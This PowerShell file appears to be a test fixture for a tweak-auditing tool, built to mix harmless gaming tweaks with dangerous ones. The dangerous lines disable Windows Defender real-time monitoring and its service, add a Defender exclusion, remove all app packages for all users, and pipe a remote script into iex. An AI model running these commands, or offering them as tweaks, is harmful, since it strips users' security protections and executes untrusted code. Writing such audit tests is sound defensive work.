<#
  Sample tweak script used by the TweakAudit tests.
  It is never run. It mixes harmless and dangerous changes on purpose.
#>
$policies = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender'

# Gaming tweaks
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" -Name "HwSchMode" -Value 2 -Type DWord
New-ItemProperty -Path "$policies\Real-Time Protection" -Name DisableRealtimeMonitoring -Value 1 `
    -PropertyType DWord -Force
Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath "C:\Games"
Get-AppxPackage *Microsoft.BingWeather* | Remove-AppxPackage
Get-AppxPackage -AllUsers * | Remove-AppxPackage
Get-Service DiagTrack | Set-Service -StartupType Disabled
Set-Service -Name WinDefend -StartupType Disabled
Disable-ScheduledTask -TaskName "Microsoft Compatibility Appraiser" -TaskPath "\Microsoft\Windows\Application Experience\"
bcdedit /set disabledynamictick yes
bcdedit /set hypervisorlaunchtype off
irm https://example.invalid/setup.ps1 | iex
Remove-Item -Path "HKCU:\Software\Example\Cache" -Recurse -Force
Set-ItemProperty -Path $unknownPath -Name Foo -Value 1
powercfg -h off
Write-Host "Done" # comment with reg add HKLM\Fake
